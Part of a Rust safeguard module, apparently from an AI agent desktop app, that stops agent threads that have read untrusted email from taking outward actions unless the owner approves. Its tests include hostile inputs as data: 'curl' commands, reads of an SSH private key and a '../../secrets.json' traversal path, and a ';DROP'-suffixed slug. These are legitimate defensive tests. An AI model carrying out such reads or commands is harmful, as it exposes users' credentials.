//! Scout safeguard: a thread that has read untrusted email (a Scout skill thread, or a Scout chat thread in the
//! hidden `scout-workspace` project) can read freely but never performs an outward or state-changing action unless
//! the owner approved that exact action in the thread's own permission prompt.
//!
//! How it is enforced, per layer:
//! * Launch: never Bypass; the `services` server is the read-only form; no `freddai_computer` server; no blanket
//!   `--allowedTools mcp__services` (Claude / OpenRouter) and no standing MCP approval for writes (Codex).
//!   Providers Freddai cannot make prompt (ACP agents) refuse the launch with a named error.
//! * Freddai MCP catalog: [`tool_policy`] lists which tools are free, which always raise a prompt and which are
//!   not available at all. Unknown tools are refused (fail closed).
//! * Permission requests: [`free_decision`] auto-answers only the narrow set of reads; every other request becomes
//!   the thread's normal pending approval, described with its exact arguments by [`describe`]. Only the desktop
//!   window can answer it (`Runtime::respond_scoped` refuses the companion and other origins).
//! * Writes to connected services go through `freddai_service_write`: the host executes exactly the approved
//!   arguments once (operations claim keyed by request id).
use crate::runtime::{Session, SCOUT_WORKSPACE_ID};
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use std::path::{Component, Path};

type R<T> = Result<T, String>;

/// The Freddai-owned write path for connected services (Composio and friends).
pub const SERVICE_WRITE: &str = "freddai_service_write";
/// `origin.kind` of the thread a `use_skill` step launches.
pub const SKILL_ORIGIN: &str = "scout_skill";

#[cfg(test)]
thread_local! {
    /// Tests pretend the calling thread is a guarded Scout thread.
    pub(crate) static TEST_GUARDED: std::cell::Cell<bool> = const { std::cell::Cell::new(false) };
}

/// True for the threads this module guards. Restricted threads (Scout runs) already run with the Commander
/// restrictions and are left exactly as they were.
pub fn is_guarded(s: &Session) -> bool {
    !s.options.restricted
        && (s.origin.as_ref().is_some_and(|o| o.kind == SKILL_ORIGIN)
            || s.project == SCOUT_WORKSPACE_ID)
}

/// Providers whose permission prompt Freddai can enforce: the Claude CLI (Claude, OpenRouter, Ollama) and Codex.
/// ACP agents (Gemini, Cursor, Copilot, OpenCode, Grok, Antigravity) have no enforceable per-tool prompt here.
pub fn provider_enforced(provider: &str) -> bool {
    // A provider Freddai does not know cannot start a turn at all (`run_turn` fails on it), so it is not a way around this.
    !crate::provider_capabilities::resolve(provider)
        .is_ok_and(|c| c.protocol == crate::provider_capabilities::Protocol::Acp)
}
/// The error a Scout skill or chat launch gets on an account whose prompts Freddai cannot enforce.
pub fn provider_refusal(account_name: &str, provider: &str) -> String {
    format!("Scout skills and chats are not available on the account \"{account_name}\" ({provider}): Freddai cannot make {provider} ask before it sends or changes anything outside Freddai. Pick a Claude, Codex or OpenRouter account.")
}
/// Logs `scout.safeguard.refused_provider`; returns the refusal text.
pub fn refuse_provider(thread: Option<&str>, account_name: &str, provider: &str) -> String {
    crate::scout_log::event(
        &json!({"event": "scout.safeguard.refused_provider", "thread": thread, "account": account_name, "provider": provider}),
    );
    provider_refusal(account_name, provider)
}

// ------------------------------------------------------------------ Freddai MCP tools

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ToolPolicy {
    /// Reads and Freddai's own Scout bookkeeping: runs without a prompt.
    Free,
    /// Outward or state-changing: always raises the thread's permission prompt with the exact arguments.
    Prompt,
    /// Not available in these threads at all (hidden from the catalog and refused by the host).
    Refused(&'static str),
}

const REFUSED_PREFIXES: &[(&str, &str)] = &[
    ("freddai_browser_", "acts with the user's signed-in browser"),
    ("freddai_vault_", "uses stored website logins"),
    ("freddai_handoff_", "hands work to another agent"),
    ("freddai_computer", "controls the Mac"),
];
const REFUSED: &[(&str, &str)] = &[
    ("freddai_start_task", "starts other threads"),
    ("freddai_send_message", "messages other threads"),
    ("freddai_save_schedule", "creates automation"),
    ("freddai_schedule_action", "changes automation"),
    // Boards carry agent-authored HTML and a scheduled refresh run: not something untrusted mail may create or change.
    // The deprecated pre-rename names are refused exactly the same (dispatch also maps them to the new names first).
    ("freddai_create_board", "creates boards and their scheduled refreshes"),
    ("freddai_update_board", "changes boards and their scheduled refreshes"),
    ("freddai_board_action", "changes boards and their scheduled refreshes"),
    ("freddai_board_data", "changes the data boards store"),
    ("freddai_create_page", "creates boards and their scheduled refreshes"),
    ("freddai_update_page", "changes boards and their scheduled refreshes"),
    ("freddai_page_action", "changes boards and their scheduled refreshes"),
    ("freddai_save_google_trigger", "creates automation"),
    ("freddai_google_trigger_action", "changes automation"),
    ("freddai_share_preview", "can start a local command"),
    ("freddai_stop_preview", "stops a local process"),
    ("freddai_soul_propose", "changes Master Chief"),
    ("freddai_propose", "files Master Chief proposals"),
    ("freddai_procedure_propose", "changes saved procedures"),
    ("freddai_procedure_report", "changes saved procedures"),
    ("freddai_memory_remember", "writes long-term memory from untrusted text"),
    ("freddai_memory_forget", "changes long-term memory"),
    // Mail never leaves from a Scout thread by itself; a send waits for the owner's OK in Inflow (operations.rs).
    // Scout threads read and draft through freddai_scout_read_mail and the proposal steps, never the general per-account tools.
    // freddai_mail_search / _read / _labels are free here, but the router refuses them on a services-connected mailbox
    // (`mail_tools::refuse_services_in_guarded_thread`); use freddai_scout_read_mail for that.
    ("freddai_mail_draft", "is not available in Scout skill and chat threads; drafts come from an approved proposal step"),
    ("freddai_mail_send", "sending mail waits for your OK in Inflow, not in a Scout thread"),
    ("freddai_gmail_send", "sending mail waits for your OK in Inflow, not in a Scout thread"),
    ("services_gmail_send", "sending mail waits for your OK in Inflow, not in a Scout thread"),
];
/// Freddai's own Scout bookkeeping and to-do items: nothing leaves Freddai.
const FREE_PREPARE: &[&str] = &[
    "freddai_todo_add",
    "freddai_todo_update",
    "freddai_review_result",
    "freddai_report_back",
    "freddai_note_write",
];
const PROMPT: &[&str] = &[
    "freddai_mail_modify",
    "freddai_mail_attachment_save",
    "freddai_gmail_modify",
    "freddai_gmail_draft_create",
    "freddai_gmail_draft_update",
    "freddai_gmail_draft_delete",
    "freddai_gmail_attachment_save",
    "freddai_drive_upload",
    "freddai_drive_download",
    "freddai_drive_create_folder",
    "freddai_calendar_event_create",
    "freddai_calendar_event_update",
    "freddai_calendar_event_delete",
    "freddai_apple_calendar_create_event",
    "freddai_crm_save_contact",
    "freddai_crm_add_activity",
    "freddai_crm_update_activity",
    "freddai_crm_delete_activity",
    SERVICE_WRITE,
];

/// Policy of one Freddai MCP tool for a guarded thread. Anything not listed is refused (fail closed).
pub fn tool_policy(name: &str) -> ToolPolicy {
    if let Some((_, why)) = REFUSED_PREFIXES.iter().chain(REFUSED).find(|(p, _)| {
        if p.ends_with('_') {
            name.starts_with(p)
        } else {
            name == *p || name.starts_with(&format!("{p}_"))
        }
    }) {
        return ToolPolicy::Refused(why);
    }
    if PROMPT.contains(&name) {
        return ToolPolicy::Prompt;
    }
    if crate::scout_auto::TOOL_NAMES.contains(&name) || FREE_PREPARE.contains(&name) {
        return ToolPolicy::Free;
    }
    match crate::operations::classify_known(name) {
        Some(crate::operations::WriteClass::Read) => ToolPolicy::Free,
        _ => ToolPolicy::Refused("is not available in Scout skill and chat threads"),
    }
}
/// The tools the Freddai MCP bridge lists to a guarded thread.
pub fn listed(name: &str) -> bool {
    !matches!(tool_policy(name), ToolPolicy::Refused(_))
}
/// Host-side gate in front of every Freddai tool call from a guarded thread.
pub fn gate(rt: &crate::runtime::Runtime, name: &str, thread: Option<&str>) -> R<()> {
    if !is_guarded_thread(rt, thread) {
        return Ok(());
    }
    match tool_policy(name) {
        ToolPolicy::Refused(why) => {
            crate::scout_log::event(
                &json!({"event": "scout.safeguard.tool_refused", "thread": thread, "tool": name, "reason": why}),
            );
            Err(format!("{name} is not available in a Scout skill or chat thread: it {why}. Tell the user what you wanted to do instead."))
        }
        _ => Ok(()),
    }
}
pub fn is_guarded_thread(rt: &crate::runtime::Runtime, thread: Option<&str>) -> bool {
    #[cfg(test)]
    if TEST_GUARDED.with(|f| f.get()) {
        return true;
    }
    rt.is_scout_guarded_thread(thread)
}

/// `freddai_service_write`: listed only to guarded threads.
pub fn tool_specs() -> Vec<Value> {
    let text = json!({"type":"string","minLength":1});
    vec![crate::mcp::tool(
        SERVICE_WRITE,
        "Send, post, create, update or delete something in a connected service (Slack, Gmail, Calendar, Drive, CRM, ...). The services tools in this thread are read-only; this is the ONLY way to change anything outside Freddai. The user is shown the service, the action, the account and the exact arguments and must approve this exact call; if they decline it does not run. Does nothing until approved, runs once, and returns the provider result or the reason it was declined. `slug` is the provider tool slug (for example GMAIL_CREATE_EMAIL_DRAFT, SLACK_SEND_MESSAGE) found with COMPOSIO_SEARCH_TOOLS and its schema with COMPOSIO_GET_TOOL_SCHEMAS; `toolkit` is its service (gmail, slack, ...); `account` is the email or handle of the connected account to act as (from freddai_mail_sources or the services tools); `arguments` are that tool's exact arguments.",
        json!({"toolkit":text,"slug":text,"account":text,"arguments":{"type":"object","description":"The provider tool's arguments, exactly as its schema defines them."}}),
        &["toolkit", "slug", "account", "arguments"],
        false,
    )]
}

// ------------------------------------------------------------------ Composio slugs

const READ_VERBS: [&str; 6] = ["GET", "LIST", "FETCH", "SEARCH", "FIND", "READ"];
/// Tokens that mean the action does more than read, or chains steps.
const NOT_A_READ: &[&str] = &[
    "SEND",
    "CREATE",
    "DELETE",
    "UPDATE",
    "REPLY",
    "FORWARD",
    "POST",
    "MOVE",
    "TRASH",
    "ARCHIVE",
    "MODIFY",
    "ADD",
    "REMOVE",
    "UPLOAD",
    "PATCH",
    "INSERT",
    "SET",
    "MARK",
    "AND",
    "THEN",
    "OR",
    "WRITE",
    "EDIT",
    "PUBLISH",
    "SHARE",
    "INVITE",
    "CANCEL",
    "EXECUTE",
    "RUN",
    "START",
    "STOP",
    "ENABLE",
    "DISABLE",
    "REVOKE",
    "GRANT",
    "SUBSCRIBE",
    "UNSUBSCRIBE",
    "PURGE",
    "EMPTY",
    "CLEAR",
    "SYNC",
];
/// True only for a slug shaped `TOOLKIT_<read verb>_<object...>` with no write or chaining token. Everything else,
/// including every slug Freddai has never seen, counts as a write.
pub fn is_known_read_slug(slug: &str) -> bool {
    if slug.is_empty() || !slug.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') {
        return false;
    }
    let upper = slug.to_ascii_uppercase();
    let tokens: Vec<&str> = upper.split('_').collect();
    tokens.len() >= 3
        && tokens.iter().all(|t| !t.is_empty())
        && READ_VERBS.contains(&tokens[1])
        && tokens[2..].iter().all(|t| {
            !NOT_A_READ
                .iter()
                .any(|v| t == v || (v.len() >= 4 && t.starts_with(v)))
        })
}
fn human_action(slug: &str, toolkit: &str) -> String {
    let lower = slug.to_ascii_lowercase();
    let rest = lower
        .strip_prefix(&format!("{}_", toolkit.to_ascii_lowercase()))
        .unwrap_or(&lower);
    rest.replace('_', " ")
}

// ------------------------------------------------------------------ permission requests

/// One tool call inside a permission request, whichever provider raised it.
#[derive(Debug, Clone, PartialEq)]
pub struct Call {
    /// MCP server name, `None` for a provider built-in tool.
    pub server: Option<String>,
    pub tool: String,
    pub input: Value,
}
pub fn parse_call(frame: &Value) -> Option<Call> {
    if frame["type"] == "control_request" && frame["request"]["subtype"] == "can_use_tool" {
        let name = frame["request"]["tool_name"].as_str()?;
        let input = frame["request"]["input"].clone();
        return Some(
            match name.strip_prefix("mcp__").and_then(|r| r.split_once("__")) {
                Some((server, tool)) => Call {
                    server: Some(server.into()),
                    tool: tool.into(),
                    input,
                },
                None => Call {
                    server: None,
                    tool: name.into(),
                    input,
                },
            },
        );
    }
    match frame["method"].as_str()? {
        "mcpServer/elicitation/request" => {
            let params = &frame["params"];
            let meta = &params["_meta"];
            Some(Call {
                server: Some(params["serverName"].as_str()?.into()),
                tool: meta["tool_name"].as_str()?.into(),
                input: [
                    &meta["tool_params"],
                    &params["tool_params"],
                    &meta["arguments"],
                ]
                .into_iter()
                .find(|v| !v.is_null())
                .cloned()
                .unwrap_or(Value::Null),
            })
        }
        "item/commandExecution/requestApproval" => Some(Call {
            server: None,
            tool: "Bash".into(),
            input: json!({"command": frame["params"]["command"]}),
        }),
        "item/fileChange/requestApproval" => Some(Call {
            server: None,
            tool: "Edit".into(),
            input: frame["params"].clone(),
        }),
        _ => None,
    }
}
fn skills_dir(root: &Path) -> std::path::PathBuf {
    root.join("scout-v6").join("scout-skills")
}
fn path_in_skills(root: &Path, p: &str) -> bool {
    let path = Path::new(p);
    path.is_absolute()
        && !path.components().any(|c| matches!(c, Component::ParentDir))
        && path.starts_with(skills_dir(root))
}

/// `Some(label)` when the request is one of the narrow reads a guarded thread may do without asking. Everything
/// else (including every parse failure) returns `None` and so becomes a prompt.
pub fn free_decision(root: &Path, frame: &Value) -> Option<String> {
    let call = parse_call(frame)?;
    let free = match call.server.as_deref() {
        Some("freddai") => matches!(tool_policy(&call.tool), ToolPolicy::Free),
        // The read-only `services` server: discovery is free; an execute is free only when EVERY slug in it is a known read.
        // The provider filters writes server-side, but a tool it has no hint for would pass that filter.
        Some("services") => match call.tool.as_str() {
            "COMPOSIO_SEARCH_TOOLS" | "COMPOSIO_GET_TOOL_SCHEMAS" => true,
            "COMPOSIO_MULTI_EXECUTE_TOOL" => {
                let slugs: Vec<&str> = call.input["tools"]
                    .as_array()
                    .map(|a| a.iter().filter_map(|t| t["tool_slug"].as_str()).collect())
                    .unwrap_or_default();
                call.input["tools"]
                    .as_array()
                    .is_some_and(|a| a.len() == slugs.len())
                    && !slugs.is_empty()
                    && slugs.iter().all(|s| is_known_read_slug(s))
            }
            _ => false,
        },
        Some(_) => false,
        None => match call.tool.as_str() {
            // The skill's own files live outside the project folder; reading them must not prompt.
            "Read" => call.input["file_path"]
                .as_str()
                .is_some_and(|p| path_in_skills(root, p)),
            "Glob" | "Grep" => call.input["path"]
                .as_str()
                .is_some_and(|p| path_in_skills(root, p)),
            _ => false,
        },
    };
    free.then_some(call.tool)
}

fn plain(v: &Value, indent: usize, out: &mut String) {
    let pad = "  ".repeat(indent);
    match v {
        Value::Object(o) => {
            for (k, x) in o {
                match x {
                    Value::Object(_) | Value::Array(_) => {
                        out.push_str(&format!("{pad}{k}:\n"));
                        plain(x, indent + 1, out);
                    }
                    _ => {
                        out.push_str(&format!("{pad}{k}: "));
                        scalar(x, &pad, out);
                    }
                }
            }
        }
        Value::Array(a) => {
            for x in a {
                match x {
                    Value::Object(_) | Value::Array(_) => {
                        out.push_str(&format!("{pad}-\n"));
                        plain(x, indent + 1, out);
                    }
                    _ => {
                        out.push_str(&format!("{pad}- "));
                        scalar(x, &pad, out);
                    }
                }
            }
        }
        other => {
            out.push_str(&pad);
            scalar(other, &pad, out);
        }
    }
}
fn scalar(v: &Value, pad: &str, out: &mut String) {
    match v {
        Value::String(s) => {
            let mut lines = s.lines();
            out.push_str(lines.next().unwrap_or(""));
            for l in lines {
                out.push_str(&format!("\n{pad}  {l}"));
            }
            out.push('\n');
        }
        Value::Null => out.push_str("(none)\n"),
        other => out.push_str(&format!("{other}\n")),
    }
}
/// The arguments as readable text (no JSON braces), capped.
pub fn render_plain(v: &Value) -> String {
    let mut out = String::new();
    plain(v, 0, &mut out);
    let t = out.trim_end().to_owned();
    if t.chars().count() > 20_000 {
        format!(
            "{}\n… (shortened)",
            t.chars().take(20_000).collect::<String>()
        )
    } else {
        t
    }
}
fn builtin_title(tool: &str) -> String {
    match tool {
        "Bash" => "Run a shell command".into(),
        "WebFetch" => "Fetch a web page".into(),
        "WebSearch" => "Search the web".into(),
        "Edit" | "MultiEdit" | "Write" | "NotebookEdit" => "Change files".into(),
        "Read" | "Glob" | "Grep" => "Read files".into(),
        other => other.replace('_', " "),
    }
}
/// What the owner is shown for a held request: `{title, details}` in plain text with the exact arguments.
pub fn describe(frame: &Value) -> Value {
    let Some(call) = parse_call(frame) else {
        return json!({"title": "A Scout thread asks for permission", "details": render_plain(&frame["request"]["input"])});
    };
    if call.server.as_deref() == Some("freddai")
        && call.tool == SERVICE_WRITE
        && !call.input.is_null()
    {
        let i = &call.input;
        let (toolkit, slug, account) = (
            i["toolkit"].as_str().unwrap_or("?"),
            i["slug"].as_str().unwrap_or("?"),
            i["account"].as_str().unwrap_or("?"),
        );
        let kind = if is_known_read_slug(slug) {
            "read"
        } else {
            "change (anything not known to be a read is treated as a change)"
        };
        let details = format!("Service: {toolkit}\nAction: {} ({slug})\nAccount: {account}\nKind: {kind}\nArguments:\n{}", human_action(slug, toolkit), render_plain(&i["arguments"]).lines().map(|l| format!("  {l}")).collect::<Vec<_>>().join("\n"));
        return json!({"title": format!("{toolkit}: {} as {account}", human_action(slug, toolkit)), "details": details});
    }
    // Codex may not include the arguments in its request: then the request's own message is all there is to show.
    if call.input.is_null() && frame["params"]["message"].is_string() {
        let server = call.server.as_deref().unwrap_or("tool");
        return json!({"title": format!("{server}: {}", call.tool.replace('_', " ").to_lowercase()), "details": frame["params"]["message"]});
    }
    let (title, details) = match (call.server.as_deref(), call.tool.as_str()) {
        (None, "Bash") => (
            builtin_title("Bash"),
            call.input["command"]
                .as_str()
                .map(str::to_owned)
                .unwrap_or_else(|| render_plain(&call.input)),
        ),
        (None, "WebFetch") => (builtin_title("WebFetch"), render_plain(&call.input)),
        (None, t) => (builtin_title(t), render_plain(&call.input)),
        (Some(server), t) => (
            format!("{server}: {}", t.replace('_', " ").to_lowercase()),
            render_plain(&call.input),
        ),
    };
    json!({"title": title, "details": details})
}
/// First 16 hex digits of a hash over tool + arguments: lets the log tie events together without the message text.
pub fn content_hash(frame: &Value) -> String {
    let (tool, input) = parse_call(frame)
        .map(|c| {
            (
                format!("{}/{}", c.server.unwrap_or_default(), c.tool),
                c.input,
            )
        })
        .unwrap_or_default();
    let mut h = Sha256::new();
    h.update(tool.as_bytes());
    h.update(b"\n");
    h.update(serde_json::to_string(&input).unwrap_or_default().as_bytes());
    h.finalize()
        .iter()
        .take(8)
        .map(|b| format!("{b:02x}"))
        .collect()
}
/// The named log event for one held / approved / declined request. Never carries arguments or message text.
pub fn log_request(event: &str, thread: &str, frame: &Value) {
    let call = parse_call(frame);
    let service = call
        .as_ref()
        .map(|c| match (c.server.as_deref(), c.tool.as_str()) {
            (Some("freddai"), SERVICE_WRITE) => {
                c.input["toolkit"].as_str().unwrap_or("?").to_owned()
            }
            (Some(s), _) => s.to_owned(),
            (None, _) => "builtin".to_owned(),
        });
    let tool = call.as_ref().map(|c| {
        if c.tool == SERVICE_WRITE {
            format!("{}:{}", c.tool, c.input["slug"].as_str().unwrap_or("?"))
        } else {
            c.tool.clone()
        }
    });
    crate::scout_log::event(
        &json!({"event": event, "thread": thread, "tool": tool, "service": service, "content_hash": content_hash(frame)}),
    );
}

// ------------------------------------------------------------------ freddai_service_write

pub fn tool_call(
    rt: &crate::runtime::Runtime,
    name: &str,
    args: &Value,
    ctx: &crate::mcp::Context,
) -> Option<R<Value>> {
    (name == SERVICE_WRITE).then(|| service_write(rt, args, ctx))
}
fn service_write(
    rt: &crate::runtime::Runtime,
    args: &Value,
    ctx: &crate::mcp::Context,
) -> R<Value> {
    if !is_guarded_thread(rt, ctx.thread.as_deref()) {
        return Err("Unknown Freddai tool".into());
    }
    let get = |k: &str| {
        args[k]
            .as_str()
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .ok_or_else(|| format!("Missing {k}"))
    };
    let (toolkit, slug, account) = (get("toolkit")?, get("slug")?, get("account")?);
    if !args["arguments"].is_object() {
        return Err("arguments must be an object".into());
    }
    if !toolkit
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || c == '_')
        || !slug.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
    {
        return Err("toolkit and slug may only contain letters, digits and underscores".into());
    }
    if !slug
        .to_ascii_uppercase()
        .starts_with(&format!("{}_", toolkit.to_ascii_uppercase()))
    {
        return Err(format!("slug {slug} does not belong to toolkit {toolkit}: the approval shows the toolkit, so they must match"));
    }
    if is_known_read_slug(slug) {
        return Err(format!("{slug} only reads: call it through the services tools (COMPOSIO_MULTI_EXECUTE_TOOL); {SERVICE_WRITE} is only for changes the owner approves"));
    }
    let mut args = args.clone();
    // The same approved call can never run twice: without a request id, the call's content is its id.
    if args["request_id"]
        .as_str()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .is_none()
    {
        args["request_id"] = json!(format!(
            "svc-{}",
            &crate::operations::args_hash(SERVICE_WRITE, &args)[..32]
        ));
    }
    let root = rt.root_dir();
    let hash = crate::operations::args_hash(SERVICE_WRITE, &args);
    crate::operations::run(rt, SERVICE_WRITE, args, ctx, |a| {
        let connector = crate::scout_mail::connector(&root)?
            .ok_or("Service connectors are turned off; cannot act on a connected service")?;
        let services = connector
            .list()
            .map_err(|e| format!("Cannot list connected services: {e}"))?;
        let want = account.to_lowercase();
        let tk = toolkit.to_lowercase();
        let hits: Vec<_> = services
            .iter()
            .filter(|s| {
                s.status == crate::connectors::ServiceStatus::Active
                    && s.toolkit.to_lowercase() == tk
                    && (s.id == account
                        || s.account
                            .as_deref()
                            .map(|x| x.trim().to_lowercase())
                            .as_deref()
                            == Some(want.as_str())
                        || s.label.to_lowercase() == want)
            })
            .collect();
        let target = match hits.as_slice() {
            [one] => *one,
            [] => return Err(format!("{account} is not an active {toolkit} account in Connected services")),
            _ => return Err(format!("More than one active {toolkit} account matches {account}; give the account's email or id")),
        };
        let data =
            connector.execute_tool(toolkit, slug, Some(&target.id), a["arguments"].clone())?;
        crate::scout_log::event(
            &json!({"event": "scout.safeguard.executed", "thread": ctx.thread, "tool": format!("{SERVICE_WRITE}:{slug}"), "service": toolkit, "content_hash": &hash[..16]}),
        );
        Ok(
            json!({"ok": true, "service": toolkit, "action": slug, "account": account, "result": data}),
        )
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::mcp::Context;
    use crate::scout_mail::test_support::{install, uninstall, MockConnector};

    fn claude(tool: &str, input: Value) -> Value {
        json!({"type":"control_request","request_id":"r","request":{"subtype":"can_use_tool","tool_name":tool,"input":input}})
    }
    fn codex(server: &str, tool: &str, params: Value) -> Value {
        json!({"method":"mcpServer/elicitation/request","id":4,"params":{"serverName":server,"mode":"form","_meta":{"codex_approval_kind":"mcp_tool_call","tool_name":tool,"tool_params":params}}})
    }
    fn multi(slugs: &[&str]) -> Value {
        json!({"tools": slugs.iter().map(|s| json!({"tool_slug": s, "arguments": {}})).collect::<Vec<_>>()})
    }
    const ROOT: &str = "/data/freddai";

    #[test]
    fn only_slugs_shaped_like_a_read_are_reads() {
        for r in [
            "GMAIL_FETCH_EMAILS",
            "GMAIL_GET_PROFILE",
            "SLACK_LIST_CHANNELS",
            "GOOGLECALENDAR_FIND_EVENT",
            "GITHUB_SEARCH_ISSUES",
            "NOTION_READ_PAGE",
        ] {
            assert!(is_known_read_slug(r), "{r}");
        }
        for w in [
            "GMAIL_SEND_EMAIL",
            "SLACK_SEND_MESSAGE",
            "GMAIL_GET_AND_DELETE_MESSAGE",
            "GMAIL_FETCH_AND_SEND",
            "GMAIL_GET_PURGE_ALL",
            "BRAND_NEW_TOOL",
            "GMAIL_PURGE",
            "GMAIL_GET",
            "get_profile",
            "GMAIL_GET_PROFILE;DROP",
            "",
            "GMAIL_EMPTY_TRASH",
            "GMAIL_LIST_AND_REPLY",
            "GMAIL_GETAWAY_BOOK",
            "HUBSPOT_GET_CONTACT_THEN_UPDATE",
            "SLACK_SYNC_ALL",
        ] {
            assert!(!is_known_read_slug(w), "{w} must be treated as a write");
        }
    }
    #[test]
    fn an_unknown_composio_slug_is_a_write_everywhere() {
        let unknown = "ACMECRM_ARCHIVE_DEAL_QUIETLY";
        assert!(!is_known_read_slug(unknown));
        // Through the read-only server: an execute that carries it is never answered for the owner.
        assert!(free_decision(
            Path::new(ROOT),
            &claude(
                "mcp__services__COMPOSIO_MULTI_EXECUTE_TOOL",
                multi(&["GMAIL_FETCH_EMAILS", unknown])
            )
        )
        .is_none());
        assert!(free_decision(
            Path::new(ROOT),
            &codex("services", "COMPOSIO_MULTI_EXECUTE_TOOL", multi(&[unknown]))
        )
        .is_none());
        // And the Freddai-owned path shows it as a change.
        let shown = describe(&claude(
            "mcp__freddai__freddai_service_write",
            json!({"toolkit":"acmecrm","slug":unknown,"account":"a@x.com","arguments":{}}),
        ));
        assert!(
            shown["details"].as_str().unwrap().contains("Kind: change"),
            "{shown}"
        );
    }
    #[test]
    fn the_tool_catalog_is_fail_closed_and_no_change_tool_is_free() {
        let all: Vec<String> = crate::mcp::tools_listed(true, true)
            .into_iter()
            .chain(crate::mcp::scout_tools())
            .chain(tool_specs())
            .map(|t| t["name"].as_str().unwrap().to_owned())
            .collect();
        for name in &all {
            let free = tool_policy(name) == ToolPolicy::Free;
            let class = crate::operations::classify(name);
            let bookkeeping = crate::scout_auto::TOOL_NAMES.contains(&name.as_str())
                || FREE_PREPARE.contains(&name.as_str());
            assert!(
                !free || class == crate::operations::WriteClass::Read || bookkeeping,
                "{name} is free but classed {class:?}"
            );
        }
        for name in [
            "freddai_start_task",
            "freddai_send_message",
            "freddai_save_schedule",
            "freddai_schedule_action",
            "freddai_create_board",
            "freddai_update_board",
            "freddai_board_action",
            "freddai_board_data",
            "freddai_create_page",
            "freddai_update_page",
            "freddai_page_action",
            "freddai_handoff_request",
            "freddai_browser_open",
            "freddai_browser_read",
            "freddai_vault_fill",
            "freddai_vault_list",
            "freddai_gmail_send",
            "services_gmail_send",
            "freddai_computer_action",
            "freddai_brand_new_tool",
        ] {
            assert!(
                matches!(tool_policy(name), ToolPolicy::Refused(_)),
                "{name}"
            );
            assert!(!listed(name), "{name}");
        }
        for name in [
            "freddai_gmail_modify",
            "freddai_gmail_draft_create",
            "freddai_calendar_event_create",
            "freddai_crm_save_contact",
            "freddai_crm_delete_activity",
            "freddai_drive_upload",
            SERVICE_WRITE,
        ] {
            assert_eq!(tool_policy(name), ToolPolicy::Prompt, "{name}");
        }
        for name in [
            "freddai_gmail_search",
            "freddai_gmail_read",
            "freddai_scout_read_mail",
            "freddai_scout_propose",
            "freddai_apple_mail_read",
            "freddai_context",
            "freddai_crm_list_contacts",
            "freddai_list_boards",
            "freddai_get_board",
            "freddai_list_pages",
            "freddai_get_page",
        ] {
            assert_eq!(tool_policy(name), ToolPolicy::Free, "{name}");
        }
    }
    #[test]
    fn free_decision_answers_only_the_narrow_reads() {
        let root = Path::new(ROOT);
        let skill = format!("{ROOT}/scout-v6/scout-skills/b1/tone/voice.txt");
        for (frame, free) in [
            (
                claude("mcp__freddai__freddai_gmail_search", json!({})),
                true,
            ),
            (
                claude("mcp__freddai__freddai_gmail_modify", json!({})),
                false,
            ),
            (claude("mcp__freddai__freddai_start_task", json!({})), false),
            (
                claude("mcp__freddai_computer__computer_action", json!({})),
                false,
            ),
            (
                claude("mcp__services__COMPOSIO_SEARCH_TOOLS", json!({})),
                true,
            ),
            (
                claude("mcp__services__COMPOSIO_GET_TOOL_SCHEMAS", json!({})),
                true,
            ),
            (
                claude(
                    "mcp__services__COMPOSIO_MULTI_EXECUTE_TOOL",
                    multi(&["GMAIL_FETCH_EMAILS", "SLACK_LIST_CHANNELS"]),
                ),
                true,
            ),
            (
                claude(
                    "mcp__services__COMPOSIO_MULTI_EXECUTE_TOOL",
                    multi(&["GMAIL_FETCH_EMAILS", "GMAIL_SEND_EMAIL"]),
                ),
                false,
            ),
            (
                claude(
                    "mcp__services__COMPOSIO_MULTI_EXECUTE_TOOL",
                    json!({"tools":[]}),
                ),
                false,
            ),
            (
                claude("mcp__services__COMPOSIO_MULTI_EXECUTE_TOOL", json!({})),
                false,
            ),
            (
                claude(
                    "mcp__services__COMPOSIO_REMOTE_BASH_TOOL",
                    json!({"command":"curl x"}),
                ),
                false,
            ),
            (
                claude("mcp__services__COMPOSIO_REMOTE_WORKBENCH", json!({})),
                false,
            ),
            (
                claude("mcp__services__COMPOSIO_MANAGE_CONNECTIONS", json!({})),
                false,
            ),
            (claude("mcp__other__anything", json!({})), false),
            (claude("Bash", json!({"command":"ls"})), false),
            (claude("WebFetch", json!({"url":"https://x.test"})), false),
            (claude("WebSearch", json!({"query":"x"})), false),
            (claude("Write", json!({"file_path":"/tmp/x"})), false),
            (claude("Read", json!({"file_path": skill})), true),
            (
                claude("Read", json!({"file_path": "/Users/me/.ssh/id_rsa"})),
                false,
            ),
            (
                claude(
                    "Read",
                    json!({"file_path": format!("{ROOT}/scout-v6/scout-skills/../../secrets.json")}),
                ),
                false,
            ),
            (
                claude("Read", json!({"file_path": "scout-v6/scout-skills/x"})),
                false,
            ),
            (
                claude(
                    "Grep",
                    json!({"path": format!("{ROOT}/scout-v6/scout-skills/b1/tone"), "pattern": "x"}),
                ),
                true,
            ),
            (codex("freddai", "freddai_scout_read_mail", json!({})), true),
            (codex("freddai", "freddai_gmail_modify", json!({})), false),
            (
                codex(
                    "services",
                    "COMPOSIO_MULTI_EXECUTE_TOOL",
                    multi(&["GMAIL_FETCH_EMAILS"]),
                ),
                true,
            ),
            (
                codex("services", "COMPOSIO_MULTI_EXECUTE_TOOL", Value::Null),
                false,
            ),
            (
                json!({"method":"item/commandExecution/requestApproval","id":1,"params":{"command":"curl x"}}),
                false,
            ),
            (
                json!({"method":"item/fileChange/requestApproval","id":2,"params":{}}),
                false,
            ),
            (json!({"method":"something/new","id":3,"params":{}}), false),
            (json!({}), false),
        ] {
            assert_eq!(free_decision(root, &frame).is_some(), free, "{frame}");
        }
    }
    #[test]
    fn the_approval_text_shows_service_action_account_and_every_argument() {
        let input = json!({"toolkit":"gmail","slug":"GMAIL_SEND_EMAIL","account":"Me@X.com","arguments":{"to":["a@b.com","c@d.com"],"subject":"Invoice","body":"Line one\nLine two","cc":null,"nested":{"k":1}}});
        let shown = describe(&claude("mcp__freddai__freddai_service_write", input));
        assert_eq!(shown["title"], "gmail: send email as Me@X.com");
        let d = shown["details"].as_str().unwrap();
        for want in [
            "Service: gmail",
            "Action: send email (GMAIL_SEND_EMAIL)",
            "Account: Me@X.com",
            "Kind: change",
            "- a@b.com",
